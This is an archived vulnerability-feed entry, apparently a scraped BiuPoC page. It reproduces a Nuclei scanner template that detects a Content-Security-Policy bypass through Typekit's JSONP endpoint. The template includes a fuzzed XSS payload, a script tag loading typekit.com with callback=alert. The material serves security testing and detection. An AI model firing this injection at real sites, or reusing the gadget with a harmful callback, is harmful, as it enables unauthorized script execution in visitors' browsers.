---
title: 'typekit-csp-bypass: Content-Security-Policy Bypass - Typekit'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Typekit
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/typekit-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/XnXtCfhVM9dmyQujpo6dd5ahgSPvLZ1UBPsO2PhvsTpTD3OSLcD9S1YqkdLX-irxiRiqMBgLF3IPBPh0dVYwdXd9_264ERaSajdcSkI
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/typekit-csp-bypass.yaml
- https://s4e.io/tools/typekit-csp-bypass-scanner
- https://github.com/bramstein/csp-typekit
- https://helpx.adobe.com/fonts/using/content-security-policy.html
---

# typekit-csp-bypass: Content-Security-Policy Bypass - Typekit

> 数据来源：[BiuPoC](https://poc.biu.life/ti/XnXtCfhVM9dmyQujpo6dd5ahgSPvLZ1UBPsO2PhvsTpTD3OSLcD9S1YqkdLX-irxiRiqMBgLF3IPBPh0dVYwdXd9_264ERaSajdcSkI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Typekit
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: typekit-csp-bypass

info:
  name: Content-Security-Policy Bypass - Typekit
  author: Jaenact
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,typekit,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "typekit.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: typekit_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://typekit.com/api/v1/json/libraries/full?callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "typekit_csp_xss == true"
# digest: 490a00463044022011dc5487d992229aacd66195771c5f66dd637bb6f758a924b9c71536888338a3022040a721c604dcf5573c0f50313096ec4b2ac7687e34edaf5bcd4966f615382503:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_typekit-csp-bypass-content-security-policy-bypass-typekit.yaml`](../../pocs/2025/2025_typekit-csp-bypass-content-security-policy-bypass-typekit.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/typekit-csp-bypass.yaml
- https://s4e.io/tools/typekit-csp-bypass-scanner
- https://github.com/bramstein/csp-typekit
- https://helpx.adobe.com/fonts/using/content-security-policy.html
